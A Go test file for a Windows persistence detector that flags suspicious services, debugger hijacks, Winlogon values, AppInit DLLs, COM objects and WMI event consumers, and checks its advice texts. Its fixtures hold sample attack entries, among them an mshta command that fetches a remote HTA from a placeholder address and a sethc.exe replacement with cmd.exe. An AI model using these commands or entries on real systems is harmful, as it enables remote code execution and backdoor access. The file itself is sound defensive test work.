package guard

import (
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

// testPaths is a Windows with only a few files.
var testPaths = winPaths{`C:\Windows`, func(file string) bool {
	return slices.Contains([]string{`C:\Windows\System32\cmd.exe`, `C:\Windows\System32\mscoree.dll`, `C:\Windows\explorer.exe`}, file)
}}

func TestFullWindowsPath(t *testing.T) {
	for file, want := range map[string]string{
		`\SystemRoot\System32\a.exe`:   `C:\Windows\System32\a.exe`,
		`\??\C:\Tools\a.exe`:           `C:\Tools\a.exe`,
		`\??\UNC\server\share\a.exe`:   `\\server\share\a.exe`,
		`system32\svchost.exe`:         `C:\Windows\system32\svchost.exe`,
		`"C:\Program Files\A\a b.dll"`: `C:\Program Files\A\a b.dll`,
		`cmd`:                          `C:\Windows\System32\cmd.exe`,
		`explorer.exe`:                 `C:\Windows\explorer.exe`,
		`nothing.exe`:                  `nothing.exe`,
		``:                             ``,
	} {
		if got := testPaths.full(file); got != want {
			t.Errorf("%s: got %q, want %q", file, got, want)
		}
	}
}

// judged gives the reason of the only finding, or "".
func judged(t *testing.T, s Start) string {
	t.Helper()
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	found := s.Judge(signs)
	if len(found) > 1 {
		t.Fatalf("%s: %d findings", s.Name, len(found))
	}
	if len(found) == 0 {
		return ""
	}
	if found[0].Do == "" {
		t.Errorf("%s: it doesn't say what to do", s.Name)
	}
	return found[0].Why
}

func check(t *testing.T, s Start, title, when, why string) {
	t.Helper()
	if got := s.Title(); got != title {
		t.Errorf("%s: the title is %q, want %q", s.Name, got, title)
	}
	if !strings.Contains(s.When, when) {
		t.Errorf("%s: it starts %q, want %q", s.Name, s.When, when)
	}
	if got := judged(t, s); why == "" && got != "" || !strings.Contains(got, why) {
		t.Errorf("%s: the reason is %q, want %q", s.Name, got, why)
	}
}

func TestServices(t *testing.T) {
	const svchost = `C:\Windows\system32\svchost.exe -k netsvcs`
	got := readServices([]service{
		{Name: "Good", Image: `"C:\Program Files\Good App\good.exe" --service`, Type: 0x10, Start: 2},
		{Name: "Updater", Image: `C:\Users\Sara\AppData\Local\Temp\up date.exe /quiet`, Type: 0x10, Start: 2},
		{Name: "Loader", Image: `\SystemRoot\System32\cmd.exe /c mshta.exe https://203.0.113.24/update.hta`, Type: 0x10, Start: 3},
		{Name: "Shared", Image: svchost, DLL: `C:\Windows\Temp\with space.dll`, Type: 0x20, Start: 2},
		{Name: "Normal", Image: svchost, DLL: `C:\Windows\System32\normal.dll`, Type: 0x20, Start: 3},
		{Name: "Closed", Image: svchost, Type: 0x20, Start: 3, NoDLL: true},
		{Name: "ForUser", Image: svchost, DLL: `C:\Windows\System32\user.dll`, Type: 0x60, Start: 3},
		{Name: "ForUser_1ed9bc", Image: svchost, Type: 0xe0, Start: 3},
		{Name: "Alone_1ed9bc", Image: `C:\Windows\Temp\a.exe`, Type: 0xd0, Start: 3}, // no service that it is a copy of
		{Name: "Off", Image: `C:\Windows\Temp\off.exe`, Type: 0x10, Start: 4},
		{Name: "Driver", Image: `System32\drivers\disk.sys`, Type: 1, Start: 0},
		{Name: "OnlySettings"},
	}, testPaths)
	for i, want := range []struct{ name, program, when, why string }{
		{"Good", `C:\Program Files\Good App\good.exe`, "together with the computer", ""},
		{"Updater", `C:\Users\Sara\AppData\Local\Temp\up date.exe`, "together with the computer", "temporary files"},
		{"Loader", `C:\Windows\System32\cmd.exe`, "when something needs it", " "},
		{"Shared", `C:\Windows\Temp\with space.dll`, "loaded into svchost.exe", "temporary files"},
		{"Normal", `C:\Windows\System32\normal.dll`, "loaded into svchost.exe", ""},
		{"Closed", `C:\Windows\system32\svchost.exe`, "couldn't read which file", ""},
		{"ForUser", `C:\Windows\System32\user.dll`, "", ""},
		{"Alone_1ed9bc", `C:\Windows\Temp\a.exe`, "", "temporary files"},
	} {
		if i >= len(got) {
			t.Fatalf("%s is missing", want.name)
		}
		if got[i].Name != want.name || got[i].Program != want.program || got[i].From != servicesKey+`\`+want.name {
			t.Errorf("got %+v, want %+v", got[i], want)
		}
		check(t, got[i], "runs as a service", want.when, want.why)
	}
	if len(got) != 8 {
		t.Errorf("got %d services, want 8", len(got))
	}
}

func TestInPlaceOfAnotherProgram(t *testing.T) {
	with := func(s Start, signed Signed) Start { s.Signed = signed; return s }
	const debugger = `"C:\Program Files\Debugger\debug.exe" -p`
	check(t, with(readInstead("app.exe", "app.exe", debugger, testPaths), Valid), "starts in place of app.exe", "each time somebody opens app.exe", "")
	check(t, with(readInstead("app.exe", "app.exe", debugger, testPaths), Unsigned), "starts in place of app.exe", "", "Nobody signed it")
	check(t, readInstead(`app.exe\1`, `C:\App\app.exe`, `C:\Users\Sara\Downloads\a.exe`, testPaths), `starts in place of C:\App\app.exe`, "", "downloads")
	check(t, with(readInstead("sethc.exe", "sethc.exe", "cmd.exe", testPaths), Valid), "starts in place of sethc.exe", "", "without a password")
	check(t, with(readInstead("notes.exe", "notes.exe", "cmd.exe", testPaths), Valid), "starts in place of notes.exe", "", "")
	check(t, readInstead("app.exe", "app.exe", "mshta.exe https://203.0.113.24/update.hta", testPaths), "starts in place of app.exe", "", " ")

	after := readAfter("notepad.exe", `C:\Tools\watch.exe`, testPaths)
	check(t, with(after, Valid), "starts after notepad.exe", "each time notepad.exe ends", "")
	check(t, with(after, Unsigned), "starts after notepad.exe", "", "Nobody signed it")
	if after.From != exitKey+`\notepad.exe` {
		t.Errorf("got %q", after.From)
	}
}

func TestLogin(t *testing.T) {
	for _, c := range []struct {
		value, text string
		whys        []string
	}{
		{"Shell", "explorer.exe", []string{""}},
		{"Shell", `C:\WINDOWS\Explorer.exe`, []string{""}},
		{"Userinit", `C:\Windows\system32\userinit.exe,`, []string{""}},
		{"Userinit", `userinit.exe`, []string{""}},
		{"Userinit", `C:\Windows\system32\userinit.exe,C:\Program Files\App\x.exe`, []string{"", "only a program of Windows"}},
		{"Shell", `explorer.exe, C:\Users\Sara\AppData\Local\Temp\x.exe`, []string{"", "temporary files"}},
		{"Shell", `C:\Tools\shell.exe`, []string{"only a program of Windows"}},
		{"Shell", `C:\Tools\explorer.exe`, []string{"the names of the parts of Windows"}}, // the sign is clearer
		{"Shell", `explorer.exe C:\Tools\x.exe`, []string{"only a program of Windows"}},
		{"Shell", ``, nil},
	} {
		got := readLogin("HKCU", c.value, c.text, testPaths)
		if len(got) != len(c.whys) {
			t.Errorf("%s: got %d programs, want %d", c.text, len(got), len(c.whys))
			continue
		}
		for i, why := range c.whys {
			check(t, got[i], "starts when somebody logs in", "logs in", why)
		}
	}
}

func TestAppInit(t *testing.T) {
	got := readAppInit(`HKLM\X`, `C:\PROGRA~1\a.dll,C:\Windows\Temp\b.dll  c.dll`, false, testPaths)
	if len(got) != 3 {
		t.Fatalf("got %+v", got)
	}
	check(t, got[0], "is loaded into every program with a window", "each time a program with a window starts", "what you type")
	check(t, got[1], "is loaded into every program with a window", "", "temporary files")
	if strings.Contains(got[0].When, "Secure Boot") {
		t.Error("Secure Boot is off, and it says something else")
	}
	if got = readAppInit(`HKLM\X`, `a.dll`, true, testPaths); !strings.Contains(got[0].When, "Windows ignores this entry, because Secure Boot is on") {
		t.Errorf("got %q", got[0].When)
	}
	if got = readAppInit(`HKLM\X`, ` `, false, testPaths); got != nil {
		t.Errorf("got %+v for an empty value", got)
	}
}

func TestObjects(t *testing.T) {
	const id = "{11111111-2222-3333-4444-555555555555}"
	read := func(user, computer object) (Start, bool) {
		return readObject(`HKCU\X\`+id, id, user, computer, testPaths)
	}
	theirs := object{Server: `C:\Windows\System32\good.dll`}
	for name, pair := range map[string][2]object{
		"only the user has it":    {{Server: `C:\Users\Sara\AppData\Local\App\a.dll`}, {}},
		"the same file":           {{Server: `c:\windows\system32\GOOD.dll`}, theirs},
		"the same .NET file":      {{"mscoree.dll", "file:///C:/App/a.dll"}, {"mscoree.dll", "file:///C:/App/a.dll"}},
		"the same with an option": {{Server: `"C:\App\a.exe" -Embedding`}, {Server: `C:\App\a.exe /Automation`}},
	} {
		if s, ok := read(pair[0], pair[1]); ok {
			t.Errorf("%s: got %+v", name, s)
		}
	}
	other := object{Server: `C:\Users\Sara\AppData\Roaming\my app\bad.dll`}
	for signed, why := range map[Signed]string{Valid: "", Unsigned: "Nobody signed it"} {
		s, ok := read(other, theirs)
		s.Signed = signed
		if !ok || s.Program != other.Server {
			t.Fatalf("got %+v, %v", s, ok)
		}
		check(t, s, "is loaded in place of good.dll", id, why)
	}
	s, _ := read(object{Server: `C:\Windows\Temp\bad.dll`}, theirs)
	s.Signed = Valid
	check(t, s, "is loaded in place of good.dll", "", "temporary files")
	s, ok := read(object{"mscoree.dll", "file:///C:/Users/Sara/Downloads/bad.dll"}, object{"mscoree.dll", "file:///C:/App/a.dll"})
	if !ok {
		t.Fatal("a .NET object with another file isn't found")
	}
	check(t, s, "is loaded in place of a.dll", "", "downloads")
}

// The path of a library has no " around it, and not every library ends with .dll.
func TestObjectWithSpaces(t *testing.T) {
	const from = `HKCU\X\{1}\`
	theirs := object{Server: `C:\Windows\System32\good.ocx`}
	for _, file := range []string{
		`C:\Users\Sara Smith\AppData\Local\Temp\bad.ocx`,
		`C:\Users\Sara Smith\AppData\Local\Temp\bad`,
		`C:\Users\Sara Smith\AppData\Local\Temp\a.exe b\bad.ax`,
		`"C:\Users\Sara Smith\AppData\Local\Temp\bad.ocx"`,
	} {
		s, ok := readObject(from+libraryKey, "{1}", object{Server: file}, theirs, testPaths)
		if want := strings.Trim(file, `"`); !ok || s.Program != want {
			t.Errorf("got %q, want %q", s.Program, want)
		}
		check(t, s, "is loaded in place of good.ocx", "", "temporary files")
	}
	s, ok := readObject(from+"LocalServer32", "{1}", object{Server: `C:\Users\Sara Smith\a.exe -Embedding`}, object{Server: `C:\App\a.exe`}, testPaths)
	if !ok || s.Program != `C:\Users\Sara Smith\a.exe` {
		t.Errorf("a command with an option: got %q", s.Program)
	}
}

// An entry can have cmd.exe of Windows in it and still be a backdoor. So nothing may say that a known maker is
// enough, or that somebody should delete the file.
func TestDoAboutPlaces(t *testing.T) {
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	wrong := []string{"probably normal", "website of its maker", "remove it", "delete it"}
	with := func(s Start, signed Signed) Start { s.Signed = signed; return s }
	for name, s := range map[string]Start{
		"before the login":   readInstead("sethc.exe", "sethc.exe", "cmd.exe", testPaths),
		"nobody signed it":   with(readAfter("a.exe", `C:\Tools\b.exe`, testPaths), Unsigned),
		"a temporary file":   readInstead("a.exe", "a.exe", `C:\Windows\Temp\b.exe`, testPaths),
		"from the downloads": readAfter("a.exe", `C:\Users\Sara\Downloads\b.exe`, testPaths),
		"a script in WMI":    {Way: WayScript, Name: "x", Command: "Set a = 1"},
		"Winlogon":           readLogin("HKLM", "Shell", `C:\Windows\System32\cmd.exe`, testPaths)[0],
		"AppInit_DLLs":       readAppInit("HKLM", `C:\a.dll`, false, testPaths)[0],
		"a service":          with(Start{Way: WayService, Name: "x", Program: `C:\Users\Sara\a.exe`}, Unsigned),
	} {
		found := s.Judge(signs)
		if len(found) != 1 {
			t.Errorf("%s: got %+v", name, found)
			continue
		}
		file := Program{Name: "cmd.exe", Warnings: []Warning{{ID: "x", Title: "X"}}}
		for what, do := range map[string]string{
			"guard":           found[0].Do,
			"a scan":          Found{Starts: []Start{s}, Reasons: found}.Do(nil),
			"a scan, a file":  Found{Starts: []Start{s}, Reasons: found, Program: &file}.Do(nil),
			"a scan, it runs": Found{Parts: []PartID{PartRunning}, Starts: []Start{s}, Reasons: found, Program: &file}.Do(nil),
		} {
			if !strings.HasPrefix(do, "1. Don't delete anything yet. ") || !strings.Contains(do, "who knows computers well") {
				t.Errorf("%s, %s: got\n%s", name, what, do)
			}
			for _, w := range wrong {
				if strings.Contains(do, w) {
					t.Errorf("%s, %s: it says %q in\n%s", name, what, w, do)
				}
			}
		}
	}
	// A program that starts as usual keeps its text, and malware its own steps.
	if found := (Start{Name: "x", Program: `C:\Windows\Temp\b.exe`}).Judge(signs); len(found) != 1 || found[0].Do != doUnknown {
		t.Errorf("a usual program: got %+v", found)
	}
	s := readInstead("a.exe", "a.exe", `C:\Windows\Temp\b.exe`, testPaths)
	malware := Found{Reasons: s.Judge(signs), Program: &Program{Name: "b.exe", File: s.Program, Scan: Scan{Looked: true, Found: true}}}
	if do := malware.Do(nil); do != malware.Program.Do() {
		t.Errorf("malware: got\n%s", do)
	}
}

// Node.js or PowerShell says little. What they run says more, in all of these places.
func TestScriptInPlaces(t *testing.T) {
	const temp = `C:\Users\Sara Smith\AppData\Local\Temp\`
	one := func(s []Start) Start {
		t.Helper()
		if len(s) != 1 {
			t.Fatalf("got %+v", s)
		}
		return s[0]
	}
	instead := func(user, computer string) Start {
		t.Helper()
		s, ok := readObject(`HKCU\X\{1}\LocalServer32`, "{1}", object{Server: user}, object{Server: computer}, testPaths)
		if !ok {
			t.Fatalf("%s isn't found", user)
		}
		return s
	}
	event := func(c consumer) Start {
		c.Class, c.Name = "CommandLineEventConsumer", "Updater"
		return one(readConsumers(`root\subscription`, []consumer{c}, nil, nil, testPaths))
	}
	const node = `C:\Program Files\nodejs\node.exe`
	for name, c := range map[string]struct {
		s               Start
		program, script string
		why             string
	}{
		"a service":             {one(readServices([]service{{Name: "x", Image: `"` + node + `" --no-warnings "` + temp + `a.js"`, Type: 0x10, Start: 2}}, testPaths)), node, temp + "a.js", "a script from a folder for temporary files"},
		"in place of a program": {readInstead("a.exe", "a.exe", `node C:\Users\Sara\Downloads\a.js`, testPaths), "node", `C:\Users\Sara\Downloads\a.js`, "a script from your downloads"},
		"after a program":       {readAfter("a.exe", `powershell.exe -File "`+temp+`a.ps1"`, testPaths), "powershell.exe", temp + "a.ps1", "a script from a folder for temporary files"},
		"Winlogon":              {readLogin("HKLM", "Userinit", `C:\Windows\system32\userinit.exe,wscript.exe system32\a.vbs`, testPaths)[1], "wscript.exe", `C:\Windows\system32\a.vbs`, "only a program of Windows"},
		"an event":              {event(consumer{Template: `"` + node + `" "` + temp + `a.js"`}), node, temp + "a.js", "a script from a folder for temporary files"},
		"an event with a file":  {event(consumer{Program: node, Template: `x "` + temp + `a.js"`}), node, temp + "a.js", "a script from a folder for temporary files"},
		"an event without one":  {event(consumer{Program: node}), node, "", ""},
		"an object":             {instead(`"`+node+`" "`+temp+`a.js"`, `C:\App\a.exe`), node, temp + "a.js", "a script from a folder for temporary files"},
		"another script":        {instead(`"`+node+`" C:\Mine\a.js`, `"`+node+`" C:\App\b.js`), node, `C:\Mine\a.js`, ""},
		"no script":             {readInstead("a.exe", "a.exe", `"`+node+`" --version`, testPaths), node, "", ""},
	} {
		if c.s.Program != c.program || c.s.Script != c.script {
			t.Errorf("%s: got %q and %q, want %q and %q", name, c.s.Program, c.s.Script, c.program, c.script)
		}
		if why := judged(t, c.s); c.why == "" && why != "" || !strings.Contains(why, c.why) {
			t.Errorf("%s: the reason is %q, want %q", name, why, c.why)
		}
		if found := c.s.Judge(nil); len(found) > 0 && !strings.HasPrefix(found[0].Do, "1. Don't delete anything yet. ") {
			t.Errorf("%s: got\n%s", name, found[0].Do)
		}
	}
	if of := instead(`"`+node+`" C:\Mine\a.js`, `"`+node+`" C:\App\b.js`).Of; of != "b.js" {
		t.Errorf("it is loaded in place of %q", of)
	}
	if s, ok := readObject(`HKCU\X\{1}\LocalServer32`, "{1}", object{Server: `"` + node + `" C:\App\b.js`}, object{Server: `"` + strings.ToUpper(node) + `" c:\app\B.js -x`}, testPaths); ok {
		t.Errorf("the same script gives %+v", s)
	}
}

// Without the entries of Winlogon, nobody can log in. So no text may say to remove them.
func TestWinlogonMustStay(t *testing.T) {
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	paths := winPaths{`D:\Win`, func(string) bool { return false }}
	const bad = `C:\Users\Sara\Downloads\x.exe`
	for _, c := range []struct{ value, text, usual string }{
		{"Userinit", `D:\Win\system32\userinit.exe,` + bad, "`D:\\Win\\system32\\userinit.exe,` with the comma at the end."},
		{"Userinit", `mshta.exe https://203.0.113.24/a.hta`, "`D:\\Win\\system32\\userinit.exe,` with the comma at the end."},
		{"Shell", bad, "`explorer.exe`."},
	} {
		list := readLogin("HKLM", c.value, c.text, paths)
		s := list[len(list)-1]
		found := s.Judge(signs)
		if len(found) != 1 {
			t.Fatalf("%s: got %+v", c.text, found)
		}
		for name, do := range map[string]string{
			"guard":                           found[0].Do,
			"a scan":                          Found{Starts: []Start{s}, Reasons: found}.Do(nil),
			"the quarantine":                  Kept{Result: Look, StartedBy: []Start{s}}.Do(),
			"the quarantine, it still runs":   Kept{Result: Look, Running: true, StartedBy: []Start{s}}.Do(),
			"the quarantine, malware":         Kept{Result: Malware, StartedBy: []Start{s}}.Do(),
			"the quarantine, malware, runs":   Kept{Result: Malware, Running: true, StartedBy: []Start{s}}.Do(),
			"a scan, it is in the quarantine": s.doLeft(),
		} {
			for _, want := range []string{"entry `" + c.value + "`", "et it back to what Windows has", c.usual, "ask somebody who knows Windows"} {
				if !strings.Contains(do, want) {
					t.Errorf("%s, %s: %q isn't in\n%s", c.value, name, want, do)
				}
			}
			for _, wrong := range []string{"emove it", "emove that", "does nothing"} {
				if strings.Contains(do, wrong) {
					t.Errorf("%s, %s: it says %q in\n%s", c.value, name, wrong, do)
				}
			}
		}
		if do := (Kept{Result: Look, Running: true, StartedBy: []Start{s}}).Do(); !strings.HasPrefix(do, "1. The entry `") || !strings.Contains(do, "\n2. It still runs. Save your work") {
			t.Errorf("the computer starts again before the entry is right:\n%s", do)
		}
	}
	// A service can belong to Windows. Only what starts by itself as usual can go away.
	service := Start{Way: WayService, From: servicesKey + `\Shared`}
	if do := (Kept{Result: Look, StartedBy: []Start{service}}).Do(); !strings.Contains(do, "don't delete it yourself") || strings.Contains(do, "Remove it too") {
		t.Errorf("a service: got\n%s", do)
	}
}

// The signs of the handbook send people to the Task Manager, but it doesn't have these entries.
func TestSignInAnotherPlace(t *testing.T) {
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	s := Start{Name: "x", Command: "mshta.exe https://203.0.113.24/update.hta"}
	for _, way := range []Way{WayItself, WayService, WayEvent, WayLogin} {
		s.Way = way
		found := s.Judge(signs)
		if len(found) != 1 || found[0].Sign == nil {
			t.Fatalf("%d: got %+v", way, found)
		}
		if has := strings.HasSuffix(found[0].Do, "\n\n"+doOtherPlace); has != (way != WayItself) || !strings.HasPrefix(found[0].Do, found[0].Sign.Do) {
			t.Errorf("%d: got\n%s", way, found[0].Do)
		}
	}
}

func TestConsumers(t *testing.T) {
	got := readConsumers(`root\subscription`, []consumer{
		{Class: "NTEventLogEventConsumer", Name: "SCM Event Log Consumer"},
		{Class: "CommandLineEventConsumer", Name: "Updater", Template: "mshta.exe https://203.0.113.24/update.hta"},
		{Class: "CommandLineEventConsumer", Name: "Backup", Template: `"C:\Program Files\Backup\b.exe" /now`},
		{Class: "CommandLineEventConsumer", Name: `A "strange\ name`, Program: `C:\Windows\Temp\a.exe`},
		{Class: "ActiveScriptEventConsumer", Name: "Script", Script: "Set a = 1\nWScript.Echo a"},
		{Class: "ActiveScriptEventConsumer", Name: "File", File: `C:\ProgramData\App\a.vbs`},
		{Class: "CommandLineEventConsumer", Name: "Empty"},
	}, []filter{
		{"Every hour", "SELECT * FROM __InstanceModificationEvent WITHIN 60\n WHERE TargetInstance ISA 'Win32_LocalTime'"},
		{"New program", "SELECT * FROM Win32_ProcessStartTrace"},
	}, []binding{
		{`CommandLineEventConsumer.Name="Updater"`, `__EventFilter.Name="Every hour"`},
		{`\\.\root\subscription:CommandLineEventConsumer.Name="A \"strange\\ name"`, `\\.\root\subscription:__EventFilter.Name="New program"`},
		{`ActiveScriptEventConsumer.Name="Script"`, `__EventFilter.Name="Gone"`},
		{`ActiveScriptEventConsumer.Name="Backup"`, `__EventFilter.Name="New program"`}, // the same name, but another class
	}, testPaths)
	const event = "starts when something happens"
	for i, want := range []struct{ name, title, when, why string }{
		{"Updater", event, "starts it at certain times: SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE", " "},
		{"Backup", event, "it has no event that does", ""},
		{`A "strange\ name`, event, "when a program starts", "temporary files"},
		{"Script", "runs a script when something happens", "when something happens on this computer", "The whole script is in this entry"},
		{"File", event, "", ""},
	} {
		if i >= len(got) || got[i].Name != want.name {
			t.Fatalf("%s is missing in %+v", want.name, got)
		}
		check(t, got[i], want.title, want.when, want.why)
	}
	if len(got) != 5 {
		t.Errorf("got %d, want 5", len(got))
	}
	file := got[4]
	file.Signed = Unsigned
	if why := judged(t, file); !strings.Contains(why, "Nobody signed it") {
		t.Errorf("a script in a folder where everybody can write: got %q", why)
	}
}

func TestEventOf(t *testing.T) {
	for query, want := range map[string]string{
		"SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process'": "when a program starts",
		"SELECT * FROM __InstanceDeletionEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process'": "when a program ends",
		"SELECT * FROM __InstanceCreationEvent WHERE TargetInstance ISA 'Win32_LogonSession'":     "when somebody logs in",
		"SELECT * FROM Win32_VolumeChangeEvent WHERE EventType = 2":                               "when somebody connects a drive",
		"select * from RegistryKeyChangeEvent":                                                    "when something in the registry changes",
		"":                                                                                        "when something happens on this computer",
	} {
		if got := eventOf(query); got != want {
			t.Errorf("%s: got %q, want %q", query, got, want)
		}
	}
}

func TestUnreadConsumers(t *testing.T) {
	const place = `WMI: root\subscription`
	for _, c := range []struct {
		namespace string
		all       int
		admin     bool
		err       error
		want      string
	}{
		{`root\subscription`, 1, false, nil, ""},
		{`root\subscription`, 0, false, nil, place}, // Windows has one itself, so WMI hides them
		{`root\subscription`, 0, true, nil, ""},
		{`root\subscription`, 1, true, os.ErrPermission, place},
		{`root\default`, 0, false, nil, ""},
	} {
		if got := unreadConsumers(c.namespace, c.all, c.admin, c.err); got != c.want {
			t.Errorf("%+v: got %q", c, got)
		}
	}
}

// TestWatchPlaces checks that --watch says each entry once, and nothing about what somebody knows.
func TestWatchPlaces(t *testing.T) {
	known, err := OpenKnown(t.TempDir() + "/guard.json")
	if err != nil {
		t.Fatal(err)
	}
	normal := readServices([]service{{Name: "Good", Image: `C:\App\good.exe`, Type: 0x10, Start: 2}}, testPaths)
	bad := readConsumers(`root\subscription`, []consumer{{Class: "ActiveScriptEventConsumer", Name: "Updater", Script: "one"}}, nil, nil, testPaths)
	w := NewWatcher(nil, known)
	unread := []string{servicesKey}
	if got := w.LookAtStarts(normal, unread); len(got) != 0 {
		t.Errorf("a normal service gives %+v", got)
	}
	if got := w.LookAtStarts(slices.Concat(normal, bad), unread); len(got) != 1 || len(got[0].Findings) != 1 {
		t.Errorf("a new entry gives %+v", got)
	}
	closed := readServices([]service{{Name: "Closed", Image: `C:\App\c.exe`, Type: 0x10, Start: 2}}, testPaths)
	if got := w.LookAtStarts(slices.Concat(normal, bad, closed), nil); len(got) != 0 {
		t.Errorf("the second time, or in a place that nobody could read before, gives %+v", got)
	}
	if err := known.Add(bad[0].Judge(nil)...); err != nil {
		t.Fatal(err)
	}
	w = NewWatcher(nil, known)
	if got := w.LookAtStarts(bad, nil); len(got) != 0 {
		t.Errorf("somebody knows it, and it gives %+v", got)
	}
	bad[0].Command = "two"
	if got := w.LookAtStarts(bad, nil); len(got) != 1 || len(got[0].Findings) != 1 {
		t.Errorf("another script takes its place, and it gives %+v", got)
	}
}
